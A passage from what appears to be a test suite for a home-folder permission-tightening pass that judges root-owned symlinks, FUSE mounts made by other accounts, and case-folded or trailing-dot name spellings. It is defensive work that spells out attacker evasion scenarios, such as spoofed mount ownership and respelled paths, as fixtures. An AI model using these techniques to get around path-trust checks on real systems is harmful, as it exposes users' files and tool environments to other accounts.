      fs.symlinkSync(target, entry);
      control.ownedByRoot.add(entry);
      return entry;
    };

    it('takes root’s link through a chain of root’s links to root’s 0644 file as the user’s', async () => {
      rootsLink(path.join(build, 'lib.py'), rootsLink(path.join(root, 'middle.py'), rootsFile));

      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    });

    it('passes over root’s link into a loop of links, past the most links one resolution follows', async () => {
      rootsLink(path.join(root, 'l1'), path.join(root, 'l2'));
      rootsLink(path.join(root, 'l2'), path.join(root, 'l1'));
      rootsLink(path.join(build, 'loop'), path.join(root, 'l1'));

      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 1 });
      expect(warnings(FOREIGN_EVENT)).toEqual([]);
    });

    it('takes root’s relative link that climbs out of its folder with .. to root’s 0644 file as the user’s', async () => {
      rootsLink(path.join(build, 'lib.py'), path.join('..', '..', 'lib.py'));

      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    });

    it('refuses the home for root’s relative link that climbs with .. to another account’s file', async () => {
      const theirs = write(path.join(root, 'theirs.py'), 0o644);
      control.ownedByAnotherAccount.add(theirs);
      const link = rootsLink(path.join(build, 'lib.py'), path.join('..', '..', 'theirs.py'));

      expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
    });
  });

  /* The sidecar and anton read what a folder outside the home holds through
   * root's link to it, and the pass's walk never follows the link, so the
   * folder counts only by everything below it, as anton takes one. */
  describe('a folder outside the home that root’s link leads to', () => {
    let outside: string;
    let link: string;
    beforeEach(() => {
      outside = folder(path.join(root, 'opt', 'lib'), 0o755);
      control.ownedByRoot.add(outside);
      control.ownedByRoot.add(write(path.join(outside, 'site.py'), 0o644));
      control.ownedByRoot.add(folder(path.join(outside, 'pkg'), 0o755));
      control.ownedByRoot.add(write(path.join(outside, 'pkg', 'mod.py'), 0o644));
      link = path.join(folder(path.join(home, 'build'), 0o700), 'lib');
      fs.symlinkSync(outside, link);
      control.ownedByRoot.add(link);
    });
    const rootsLink = (entry: string, target: string) => {
      fs.symlinkSync(target, entry);
      control.ownedByRoot.add(entry);
      return entry;
    };

    it('takes root’s link as the user’s when nothing below the folder is another account’s or one it can write, a link below that leads back into it included', async () => {
      rootsLink(path.join(outside, 'pkg', 'up'), outside);
      rootsLink(path.join(outside, 'mod.py'), path.join('pkg', 'mod.py'));

      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
      expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
    });

    it.each([
      ['another account owns a file below it', () => {
        control.ownedByAnotherAccount.add(write(path.join(outside, 'pkg', 'theirs.py'), 0o644));
      }],
      ['root’s file below it is one others can write', () => {
        control.ownedByRoot.add(write(path.join(outside, 'pkg', 'open.py'), 0o666));
      }],
      ['a folder below it is one others can write', () => {
        control.ownedByRoot.add(folder(path.join(outside, 'pkg', 'drop'), 0o777));
      }],
      ['a link below it leads to another account’s file', () => {
        const theirs = write(path.join(root, 'theirs.py'), 0o644);
        control.ownedByAnotherAccount.add(theirs);
        rootsLink(path.join(outside, 'pkg', 'plugin.py'), theirs);
      }],
    ])('refuses the home for root’s link, as another account’s entry, when %s', async (_case, arrange) => {
      arrange();

      expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
      expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
    });

    it.each([0o755, 0o775])('does not follow a nested directory link into another tree with mode %i', async (mode) => {
      const more = folder(path.join(root, 'opt', 'more'), mode);
      control.ownedByRoot.add(more);
      if (mode === 0o775) linuxAccounts({ team: ['ops'], teamGid: fs.statSync(more).gid, admins: [{ name: 'ops', uid: process.getuid!() + 2 }] });
      const unrelated = write(path.join(more, 'unrelated.py'), 0o644);
      control.ownedByAnotherAccount.add(unrelated);
      rootsLink(path.join(outside, 'more'), more);

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'refused', refusal: 'external-link-unchecked', entry: link });
      expect(startRefusalOfHome(home)?.message).toContain(link);
      expect(control.lstatCalls).not.toContain(unrelated);
      expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
    });

    /* As root's link to the user's own file counts, whatever its mode, and
     * as anton takes such an entry; a folder of the user's there still must be
     * one no other account can write, since such an account could add an
     * entry after the look. */
    it('takes root’s link as the user’s when a file below the folder is the user’s own, whatever its mode', async () => {
      write(path.join(outside, 'pkg', 'notes.txt'), 0o666);

      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    });

    it.each([
      ['the folder itself is the user’s own, and others can write it', () => {
        fs.unlinkSync(link);
        fs.symlinkSync(folder(path.join(root, 'mine'), 0o777), link);
      }],
      ['a folder of the user’s below it is one others can write', () => {
        folder(path.join(outside, 'pkg', 'drop'), 0o777);
      }],
    ])('refuses the home for root’s link, as another account’s entry, when %s', async (_case, arrange) => {
      arrange();

      expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
    });

    /* The pass walks the home itself, and takes the user's own link there as it is. */
    it('lists no folder of the home that a link below the folder leads back to', async () => {
      const files = folder(path.join(home, 'files'), 0o700);
      fs.symlinkSync('/dev/null', path.join(files, 'quiet.log'));
      rootsLink(path.join(outside, 'pkg', 'back'), files);

      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    });

    it.each([
      ['a link below it that leads to nothing', () => rootsLink(path.join(outside, 'pkg', 'gone'), path.join(outside, 'missing'))],
      ['an entry below it whose lstat the kernel denies', () => {
        control.lstatFails = new Map([[path.join(outside, 'pkg', 'mod.py'), 'EACCES']]);
      }],
    ])('passes over root’s link, names it in the warning, and records the marker, for %s', async (_case, arrange) => {
      arrange();

      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 1 });
      expect(warnings('private_files_left_entries_root_owns_that_the_user_cannot_read')[0][4]).toEqual({ count: 1, entries: [path.join('build', 'lib')] });
    });

    it('passes over root’s link, names it in the warning, and records the marker, when it can’t list a folder below and finds nothing exposed', async () => {
      const locked = folder(path.join(outside, 'pkg', 'locked'), 0o755);
      control.ownedByRoot.add(locked);
      fs.chmodSync(locked, 0o000);
      try {
        expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 1 });

        expect(warnings('private_files_left_entries_root_owns_that_the_user_cannot_read')[0][4]).toEqual({ count: 1, entries: [path.join('build', 'lib')] });
        expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
      } finally {
        fs.chmodSync(locked, 0o755);
      }
    });
  });

  /* The pass's own walk covers the home, apart from `.moved-aside` and a `uv`
   * it moved out of the way, which it never enters, so root's link that
   * leads into one of those counts by what it holds, and one that climbs
   * above the home reaches those names through it. */
  describe('what root’s link reaches that the pass walks, or never enters', () => {
    let build: string;
    beforeEach(() => {
      build = folder(path.join(home, 'build'), 0o700);
    });
    const rootsLink = (entry: string, target: string) => {
      fs.symlinkSync(target, entry);
      control.ownedByRoot.add(entry);
      return entry;
    };

    /* The pass takes the user's own link as it is (`visitEntry`), wherever it leads. */
    it('takes root’s link to a folder in the home as the user’s, and leaves that folder to the walk', async () => {
      const lib = folder(path.join(home, 'lib'), 0o700);
      fs.symlinkSync('/dev/null', path.join(lib, 'quiet.log'));
      rootsLink(path.join(build, 'lib64'), path.join('..', 'lib'));

      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    });

    it('keeps a tool environment where root’s link leads to a folder in uv, and leaves that folder to the judgment’s walk', async () => {
      const lib = folder(path.join(home, 'uv', 'tools', 'cowork-server', 'lib'), 0o755);
      fs.symlinkSync('/dev/null', path.join(lib, 'quiet.log'));
      rootsLink(path.join(home, 'uv', 'tools', 'cowork-server', 'lib64'), 'lib');

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(fs.existsSync(path.join(home, 'uv'))).toBe(true);
      expect(warnings('private_files_discarded_a_tool_environment_another_account_could_write')).toEqual([]);
    });

    /* Another person's desktop mounts sit in the table on every multi-user
     * computer. The look at root's link asks the account directory only
     * about a top at an entry of a folder it stands in that may hold it
     * (`OthersFuse.reachedAt`), so the look reads none here, where no folder
     * it meets holds the stand-in as an entry. */
    it('reads no account directory for root’s link into the home’s .moved-aside where the table lists only another person’s desktop mounts elsewhere', async () => {
      linuxAccounts({});
      folder(path.join(home, MOVED_ASIDE_DIR), 0o700);
      const moved = folder(path.join(home, MOVED_ASIDE_DIR, '20261101T000000.000Z'), 0o700);
      folder(path.join(moved, 'sub'), 0o700);
      rootsLink(path.join(build, 'd'), path.relative(build, moved));
      const theirs = process.getuid!() + 1;
      control.mountInfo = ['gvfs', 'doc'].map((name, index) => `${36 + index} 25 0:50 / ${desktopMountElsewhere(theirs, name)} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${theirs},group_id=0,allow_other\n`).join('');

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened', skipped: 0 });
      expect([...execFile.mock.calls, ...execFileSync.mock.calls].filter(([cmd]) => String(cmd).endsWith('/getent'))).toEqual([]);
    });

    /* The pass leaves such a mount, since nothing reads it but through a
     * link like this one, and its daemon reports any owner and mode there,
     * the user's included, so only the mount table shows whose it is. */
    describe('a FUSE mount another account made below the home’s .moved-aside', () => {
      let top: string;
      beforeEach(() => {
        top = folder(path.join(home, MOVED_ASIDE_DIR, '20261101T000000.000Z'), 0o755);
        folder(path.join(top, 'sub'), 0o755);
        fs.chmodSync(path.join(home, MOVED_ASIDE_DIR), 0o700);
        control.mountInfo = `36 25 0:50 / ${top} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
      });

      it.each([
        ['to its top', () => path.relative(build, top)],
        ['through its top', () => path.join(path.relative(build, top), 'sub')],
        ['to the folder that holds it', () => path.relative(build, path.dirname(top))],
      ])('refuses the home for root’s link that leads %s, without looking at that top', async (_case, target) => {
        const link = rootsLink(path.join(build, 'd'), target());

        expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
        expect(control.lstatCalls).not.toContain(top);
      });

      it('refuses the home for root’s link to a folder outside that holds root’s link to its top, without looking at that top', async () => {
        const outside = folder(path.join(root, 'opt', 'lib'), 0o755);
        control.ownedByRoot.add(outside);
        const inner = path.join(outside, 'x');
        fs.symlinkSync(top, inner);
        control.ownedByRoot.add(inner);
        const link = rootsLink(path.join(build, 'd'), outside);

        expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
        expect(control.lstatCalls).not.toContain(top);
      });

      it('removes a uv where root’s link leads to its top', async () => {
        const server = folder(path.join(home, 'uv', 'tools', 'cowork-server'), 0o755);
        rootsLink(path.join(server, 'data'), path.relative(server, top));

        expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

        expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);
        expect(warnings('private_files_discarded_a_tool_environment_another_account_could_write')[0][4]).toEqual({ entry: path.join('uv', 'tools', 'cowork-server', 'data'), reason: 'another-owner' });
      });
    });

    it('never enumerates the parent of the home through an administrator’s alias', async () => {
      const own = write(path.join(home, 'files', 'a.txt'), 0o666);
      const unrelated = write(path.join(root, 'unrelated'), 0o666);
      const link = rootsLink(path.join(build, 'up'), root);
      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'refused', refusal: 'external-link-unchecked', entry: link });
      expect(control.lstatCalls).not.toContain(unrelated);
      expect(modeOf(own)).toBe(0o600);
    });

    it.each([
      ['the home’s .moved-aside', () => path.join('..', '..', MOVED_ASIDE_DIR)],
      ['the home itself, through which a reader reaches .moved-aside', () => path.join('..', '..')],
    ])('refuses the home for root’s link that leads to %s, which holds another account’s file', async (_case, target) => {
      control.ownedByAnotherAccount.add(write(path.join(home, MOVED_ASIDE_DIR, '20261101T000000.000Z', 'planted.txt'), 0o644));
      fs.chmodSync(path.join(home, MOVED_ASIDE_DIR), 0o700);
      const link = rootsLink(path.join(folder(path.join(home, 'projects', 'p'), 0o700), 'data'), target());

      expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
      expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
    });

    /* A link spells each name as its text does, and a volume that folds
     * case reaches the same folder by another case of its name. */
    it.runIf(FOLDS_CASE).each([['.MOVED-ASIDE'], ['.Moved-Aside']])('refuses the home for root’s link to the home’s .moved-aside spelled %s, which holds another account’s file, on a volume that folds case', async (spelled) => {
      control.ownedByAnotherAccount.add(write(path.join(home, MOVED_ASIDE_DIR, '20261101T000000.000Z', 'planted.txt'), 0o644));
      fs.chmodSync(path.join(home, MOVED_ASIDE_DIR), 0o700);
      const link = rootsLink(path.join(folder(path.join(home, 'projects', 'p'), 0o700), 'data'), path.join('..', '..', spelled));

      expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
    });

    it.runIf(FOLDS_CASE)('refuses the home for root’s link to a folder outside it that holds a link to the home’s .moved-aside spelled in another case, on a volume that folds case', async () => {
      control.ownedByAnotherAccount.add(write(path.join(home, MOVED_ASIDE_DIR, '20261101T000000.000Z', 'planted.txt'), 0o644));
      fs.chmodSync(path.join(home, MOVED_ASIDE_DIR), 0o700);
      const outside = folder(path.join(root, 'opt', 'lib'), 0o755);
      control.ownedByRoot.add(outside);
      rootsLink(path.join(outside, 'aside'), path.join(home, MOVED_ASIDE_DIR.toUpperCase()));
      const link = rootsLink(path.join(build, 'lib'), outside);

      expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
    });

    it.runIf(FOLDS_CASE)('lists none of the home’s own entries, and judges none, when root’s link spells the home in another case, on a volume that folds case', async () => {
      const own = write(path.join(home, 'files', 'a.txt'), 0o666);
      // Root's 0666 device, which refuses root's link to it.
      fs.symlinkSync('/dev/null', path.join(home, 'quiet.log'));
      rootsLink(path.join(build, 'up'), path.join('..', '..', path.basename(home).toUpperCase()));
      const listed: string[] = [];
      const readdir = fs.promises.readdir;
      vi.spyOn(fs.promises, 'readdir').mockImplementation(((entry: fs.PathLike, ...rest: unknown[]) => {
        listed.push(String(entry));
        return (readdir as (...args: unknown[]) => unknown)(entry, ...rest);
      }) as typeof fs.promises.readdir);

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened', skipped: 0 });

      expect(modeOf(own)).toBe(0o600);
      expect(listed.filter((entry) => entry.toLowerCase().startsWith(path.join(home, 'files').toLowerCase()))).toEqual([]);
    });

    it('refuses the home for root’s link that leads to a uv the pass moved out of the way and could not remove all of, which holds another account’s file', async () => {
      const discarded = path.join(home, '.cowork-discarded-uv-20261101T000000.000Z');
      control.ownedByAnotherAccount.add(write(path.join(discarded, 'tools', 'theirs.py'), 0o644));
      const unlink = fs.promises.unlink;
      vi.spyOn(fs.promises, 'unlink').mockImplementation(async (entry) => {
        if (path.basename(String(entry)) === 'theirs.py') throw Object.assign(new Error('EACCES: permission denied, unlink'), { code: 'EACCES' });
        return unlink(entry);
      });
      const link = rootsLink(path.join(build, 'old'), path.join('..', path.basename(discarded)));

      expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
    });
  });

  /* As python.org's root:admin 0775 framework folders on macOS: no other
   * account can write the folder itself, so root's link to it is passed
   * over, but the sidecar reads what it holds through the link, as through a
   * kept one, so the pass looks below it the same way. */
  describe('a folder outside the home that root’s link leads to, which its group can write, whose group holds only an administrator', () => {
    let outside: string;
    let link: string;
    beforeEach(() => {
      outside = folder(path.join(root, 'opt', 'lib'), 0o775);
      control.ownedByRoot.add(outside);
      // Another account is the user's uid plus 1 here (`foreign`), and the administrator plus 2.
      linuxAccounts({ team: ['ops'], teamGid: fs.statSync(outside).gid, admins: [{ name: 'ops', uid: process.getuid!() + 2 }] });
      control.ownedByRoot.add(write(path.join(outside, 'site.py'), 0o644));
      link = path.join(folder(path.join(home, 'build'), 0o700), 'lib');
      fs.symlinkSync(outside, link);
      control.ownedByRoot.add(link);
    });

    it('passes over root’s link, names it in the warning, and records the marker, when nothing below it is another account’s or one it can write', async () => {
      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 1 });

      expect(warnings('private_files_left_entries_root_owns_that_the_user_cannot_read')[0][4]).toEqual({ count: 1, entries: [path.join('build', 'lib')] });
      expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
    });

    it.each([
      ['root’s folder below it is one others can write', () => control.ownedByRoot.add(folder(path.join(outside, 'drop'), 0o777))],
      ['another account owns a file below it', () => control.ownedByAnotherAccount.add(write(path.join(outside, 'theirs.py'), 0o644))],
    ])('refuses the home for root’s link, as another account’s entry, when %s', async (_case, arrange) => {
      arrange();

      expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
      expect(warnings('private_files_left_entries_root_owns_that_the_user_cannot_read')).toEqual([]);
      expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
    });

    /* fusermount needs only write access to the folder it mounts on, so
     * another account can mount on root's 0777 folder below, and its daemon
     * then reports root's owner and mode there. */
    describe('with a FUSE mount another account made on root’s folder below it, whose daemon reports root’s 0755', () => {
      const theirMountAt = (top: string) => `36 25 0:50 / ${top} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
      const relink = (target: string) => {
        fs.unlinkSync(link);
        fs.symlinkSync(target, link);
      };
      let drop: string;
      beforeEach(() => {
        drop = folder(path.join(outside, 'drop'), 0o755);
        control.ownedByRoot.add(drop);
        control.ownedByRoot.add(write(path.join(drop, 'evil.py'), 0o644));
        control.mountInfo = theirMountAt(drop);
      });

      it('refuses the home for root’s link, without looking at that mount’s top', async () => {
        expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
        expect(control.lstatCalls).not.toContain(drop);
        expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
      });

      /* The start gate's rule for every spelling of a name: on a filesystem
       * that folds case, a lookup of `drop` finds the mount at `DROP`, on
       * vfat or exFAT it finds the mount at `drop.` too, and on vfat the one
       * at the 8.3 short name `DROP~1`, while the folder lists the entry by
       * one name. So in a folder that holds such a top as one of its
       * entries, the look goes on only by a name the folder's listing shows
       * byte for byte that is not that top's own name, while the listing
       * shows that top's own name byte for byte too, and every other case,
       * a listing that fails included, counts as reaching that top: a top
       * the table spells another way, or a name root's link spells another
       * way, as `drop.` or `drop ` for `drop`. Where two names differ in a
       * folder whose listing doesn't show both apart, the look compares both
       * entries' device and inode (`sameEntry`), so a table that spells a
       * folder above the top another way, as `DROP` for `drop`, still names
       * the folder the look stands in: the fs fake finds `DROP` as `drop`
       * there, as such a filesystem does. Each case returns the folder a lookup of `drop`,
       * or the name below it, reaches. */
      const theirSub = () => {
        const top = folder(path.join(drop, 'sub'), 0o755);
        control.ownedByRoot.add(top);
        control.ownedByRoot.add(write(path.join(top, 'evil.py'), 0o644));
        control.respelled.set(path.join(outside, 'DROP'), drop);
        control.mountInfo = theirMountAt(path.join(outside, 'DROP', 'sub'));
        return top;
      };
      it.each([
        ['the table spells that top in another case', () => {
          control.mountInfo = theirMountAt(path.join(outside, 'DROP'));
          return drop;
        }],
        ['root’s link spells that top in another case', () => {
          relink(path.join(outside, 'DROP', 'evil.py'));
          return drop;
        }],
        ['root’s link names that top in a folder the look can’t list, while the table spells it in another case', () => {
          control.mountInfo = theirMountAt(path.join(outside, 'DROP'));
          control.readdirFails.set(outside, 'EACCES');
          relink(path.join(drop, 'evil.py'));
          return drop;
        }],
        ['the table spells a folder above that top in another case', theirSub],
        ['the table spells that top with a dot at its end', () => {
          control.mountInfo = theirMountAt(path.join(outside, 'drop.'));
          return drop;
        }],
        ['the table names that top by an 8.3 short name', () => {
          control.mountInfo = theirMountAt(path.join(outside, 'DROP~1'));
          return drop;
        }],
        ['root’s link names that top with a dot at its end, which the folder that holds it doesn’t list', () => {
          relink(path.join(outside, 'drop.', 'evil.py'));
          return drop;
        }],
        ['root’s link names that top with a space at its end, which the folder that holds it doesn’t list', () => {
          relink(path.join(outside, 'drop ', 'evil.py'));
          return drop;
        }],
      ])('refuses the home for root’s link, without looking at that mount’s top, where %s', async (_case, arrange) => {
        const top = arrange();

        expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
        expect(control.lstatCalls.filter((entry) => entry.toLowerCase() === top.toLowerCase())).toEqual([]);
        expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
      });

      /* The table spells the folder that holds that top `DROP`, which the
       * folder outside lists only as `drop`, so the rule compares the device
       * and inode of the entry each name finds, and root's link through
       * `drop/sub` meets that top at its own name there, and the resolution
       * refuses the link before it looks `sub` up. */
      it('refuses the home for root’s link that leads through a folder above that top, which the table spells in another case, without looking at that top', async () => {
        const top = theirSub();
        relink(path.join(top, 'evil.py'));

        expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
        expect(control.lstatCalls.filter((entry) => entry.toLowerCase() === top.toLowerCase())).toEqual([]);
        expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
      });

      /* A filesystem that keeps case holds `drop` and `DROP` apart, and the
       * folder lists both, but one mounted with `nocase` can find the entry
       * that mount sits on by either name, so a listed name that folds to
       * that top's own name counts as at that top, and root's link through
       * it refuses the home with no look at that top. */
      it.skipIf(FOLDS_CASE)('refuses the home for root’s link to a file in root’s folder beside that mount, whose top differs from it only in case, though the folder lists both', async () => {
        const theirTop = folder(path.join(outside, 'DROP'), 0o755);
        control.mountInfo = theirMountAt(theirTop);
        relink(path.join(drop, 'evil.py'));

        expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
        expect(control.lstatCalls).not.toContain(theirTop);
        expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
      });

      /* The rule asks only a folder that holds such a top as one of its own
       * entries. A folder on the link's way that holds one only further
       * down, as `lib` holds `lib/drop/sub`, is looked through by any name,
       * since a lookup of one of its own entries reaches no top there. */
      it('takes root’s link to root’s file in a folder that holds that mount only further down', async () => {
        const theirTop = folder(path.join(drop, 'sub'), 0o755);
        control.mountInfo = theirMountAt(theirTop);
        relink(path.join(outside, 'site.py'));

        expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
        expect(control.lstatCalls).not.toContain(theirTop);
        expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
      });

      it('refuses the home for root’s link when that mount is made after the pass read the table, by the table read again', async () => {
        const line = control.mountInfo as string;
        control.onAnotherDevice.add(drop);
        control.mountInfo = () => (control.lstatCalls.includes(drop) ? line : '');

        expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));
      });

      /* The sidecar runs what `uv` holds, so another spelling of that
       * mount's top, which a filesystem that folds case, or drops the dots
       * at a name's end, finds at `drop`, is exposure of `uv` too. */
      it.each([
        ['that mount’s top', () => undefined],
        ['a case variant of that mount’s top', () => {
          control.mountInfo = theirMountAt(path.join(outside, 'DROP'));
        }],
        ['that mount’s top with a dot at its end', () => {
          control.mountInfo = theirMountAt(path.join(outside, 'drop.'));
        }],
      ])('removes the tool environment where root’s link there leads to that folder, while the table names %s', async (_case, arrange) => {
        arrange();
        fs.unlinkSync(link);
        write(path.join(home, 'uv', 'tools', 'cowork-server', 'bin', 'cowork-server'), 0o700);
        const inTools = path.join(home, 'uv', 'tools', 'lib');
        fs.symlinkSync(outside, inTools);
        control.ownedByRoot.add(inTools);

        expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

        expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);
        expect(warnings('private_files_discarded_a_tool_environment_another_account_could_write')[0][4]).toEqual({ entry: path.join('uv', 'tools', 'lib'), reason: 'another-owner' });
      });

      /* On vfat or exFAT a lookup of `drop.` finds `drop`, that mount's top,
       * which the folder lists, while it lists no `drop.`. */
      it('removes the tool environment where root’s link there names that mount’s top with a dot at its end, which the folder that holds it doesn’t list', async () => {
        fs.unlinkSync(link);
        write(path.join(home, 'uv', 'tools', 'cowork-server', 'bin', 'cowork-server'), 0o700);
        const inTools = path.join(home, 'uv', 'tools', 'lib');
        fs.symlinkSync(path.join(outside, 'drop.'), inTools);
        control.ownedByRoot.add(inTools);

        expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

        expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);
        expect(warnings('private_files_discarded_a_tool_environment_another_account_could_write')[0][4]).toEqual({ entry: path.join('uv', 'tools', 'lib'), reason: 'another-owner' });
        expect(control.lstatCalls.filter((entry) => entry === drop || entry.startsWith(path.join(outside, 'drop.')))).toEqual([]);
      });
    });

    it('removes the tool environment when root’s link there leads to such a folder that holds another account’s file, which the sidecar would run', async () => {
      fs.unlinkSync(link);
      write(path.join(home, 'uv', 'tools', 'cowork-server', 'bin', 'cowork-server'), 0o755);
      for (const dir of ['uv', 'uv/tools', 'uv/tools/cowork-server', 'uv/tools/cowork-server/bin']) fs.chmodSync(path.join(home, dir), 0o755);
      control.ownedByAnotherAccount.add(write(path.join(outside, 'theirs.py'), 0o644));
      const inTools = path.join(home, 'uv', 'tools', 'lib');
      fs.symlinkSync(outside, inTools);
      control.ownedByRoot.add(inTools);

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);
      expect(warnings('private_files_discarded_a_tool_environment_another_account_could_write')[0][4]).toEqual({ entry: path.join('uv', 'tools', 'lib'), reason: 'another-owner' });
    });
  });

  /* A sudo run can make root's link into a folder only root may enter, such as /root. */
  it('passes over root’s one-name link to a target behind a folder the user can’t search, rather than refuse the home', async () => {
    const locked = folder(path.join(root, 'locked'), 0o755);
    const target = write(path.join(locked, 'lib.py'), 0o644);
    control.ownedByRoot.add(target);
    fs.chmodSync(locked, 0o000);
    const link = path.join(folder(path.join(home, 'build'), 0o700), 'lib.py');
    fs.symlinkSync(target, link);
    control.ownedByRoot.add(link);
    try {
      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 1 });

      expect(warnings('private_files_left_entries_root_owns_that_the_user_cannot_read')[0][4]).toEqual({ count: 1, entries: [path.join('build', 'lib.py')] });
      expect(warnings(FOREIGN_EVENT)).toEqual([]);
    } finally {
      fs.chmodSync(locked, 0o755);
    }
  });

  /* `sudo` makes files 0644 or 0600, so a group or other write bit on root's
   * file costs nothing legitimate. The sidecar reads the home's entries by
   * their path, so one another account can write would let it read what that
   * account writes, at every later launch, since the marker would stand. */
  it.each([
    ['others can write', 0o666, () => undefined],
    ['its group can write, whose group holds another account', 0o664, (rootsFile: string) => linuxAccounts({ team: ['mallory'], teamGid: fs.statSync(rootsFile).gid })],
    ['its group can write, whose members can’t be read', 0o664, () => execFile.mockImplementation((cmd: string, _args: string[], _opts: unknown, cb: (err: Error | null) => void) => cb(new Error(`not found: ${cmd}`)))],
  ])('refuses the home for root’s one-name file that %s, as another account’s entry, and leaves it as it is', async (_case, mode, accounts) => {
    const rootsFile = write(path.join(home, 'projects', 'notes.md'), mode);
    control.ownedByRoot = new Set([rootsFile]);
    control.failChmodFor = { entry: rootsFile, code: 'EPERM' };
    accounts(rootsFile);

    expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([rootsFile]));

    expect(modeOf(rootsFile)).toBe(mode);
    expect(warnings('private_files_left_entries_root_owns_that_the_user_cannot_read')).toEqual([]);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
  });

  it('passes over root’s one-name file that its group can write, whose group holds only the user and an administrator, names it in a warning, and records the marker', async () => {
    const rootsFile = write(path.join(home, 'root-made.log'), 0o664);
    control.ownedByRoot = new Set([rootsFile]);
    control.failChmodFor = { entry: rootsFile, code: 'EPERM' };
    linuxAccounts({ team: ['ops'], teamGid: fs.statSync(rootsFile).gid, admins: [{ name: 'ops', uid: process.getuid!() + 1 }] });

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 1 });

    expect(modeOf(rootsFile)).toBe(0o664);
    const left = warnings('private_files_left_entries_root_owns_that_the_user_cannot_read');
    expect(left[0][4]).toEqual({ count: 1, entries: ['root-made.log'] });
    expect(left[0][3]).toBe(ROOTS_LEFT_MESSAGE);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
  });

  /* The mode bits miss an access list, such as macOS's deny entry, and a
   * mount option. */
  it('passes over root’s file whose mode bits let the user read it but whose access the kernel denies', async () => {
    const rootsFile = write(path.join(home, 'root-made.log'), 0o644);
    control.ownedByRoot = new Set([rootsFile]);
    control.failChmodFor = { entry: rootsFile, code: 'EPERM' };
    const access = fs.promises.access;
    vi.spyOn(fs.promises, 'access').mockImplementation(async (entry, mode) => {
      if (path.basename(String(entry)) === 'root-made.log') throw Object.assign(new Error('EACCES: permission denied, access'), { code: 'EACCES' });
      return access(entry, mode);
    });

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 1 });

    expect(warnings('private_files_left_entries_root_owns_that_the_user_cannot_read')[0][4]).toEqual({ count: 1, entries: ['root-made.log'] });
  });

